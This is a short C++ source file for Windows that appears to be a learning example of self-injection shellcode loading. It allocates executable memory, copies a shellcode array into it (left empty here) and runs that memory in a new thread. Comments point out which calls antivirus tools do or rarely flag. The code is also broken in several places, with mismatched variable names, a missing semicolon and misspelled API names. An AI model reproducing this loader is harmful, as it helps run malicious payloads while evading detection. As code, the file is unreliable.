//thhis is a simpl example of classic inkjectionit writes a program and execute it withing it self 
//rather than using another application
#include <Windows.h>

int main()
{
    unsigned char shellcode[] = "" //the shellcode goes here 
    // so the thing is taking raw shellcode and forcing another running process to execute it legitimate process that is 

    //allocating memory for the shellcode
    auto hMemory = VirtualAlloc
    (
        NULL, //WE dont mind whre the memory is allocated 
        sizeof(shellcode), //the size of the memory region
        MEM_COMMIT | MEM_RESERVE, //type of memory allocation 
        PAGE_EXECUTE_READWRITE //memory ptotection 
        //RWX makes the memroy page readable so we can copy code to it and execute 
        //this is commony flagged by modern antivirus 
    );

    //this part takes raw bytes sitting inside the unsiged char shellcode array and copies them into the allcayed hmemmory
    SIZE_T bytesWritten = 0;
    WriteProcessMemory
    (
        GetCurrentProcess(), //handle the target process and in this case its its own process 
        //unlike other OpenProcess where we require aggressive permissions to hijack an external app this one is completery normal rarely gets flagged by antivirus systems 
        hMemory, // pointer to the memory region 
        &shellcode, //pointer to the data to be written
        sizeof(shellcode), //the lenght of the data to be written
        &bytesWritten
    );

    //creatting a new thread to execute the shell code 
    //it tellls the cpu to to spin up a new worker thread inside this application and point it to the direclty to hmemory
    DWORD threadID = 0;
    auto hthread = CreateThread
    (
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)hmemory, //poiting to what we want it to execute
        NULL,
        0,
        &threadID //RECEIVE THE NEW THREAD ID WHICH HAS BEEN CREATED 
    );


    //KEEPING THE  main thread alive until the shellcode thread finishes the execution 
    WaitForsingleObject
    (
        hThread, //the handle for the wait is on
        IFINITE //THE LENGTH OF THE TIME TO WAIT 
    );

    //clode the thread handle
    CloseHandle(hthread);
        
}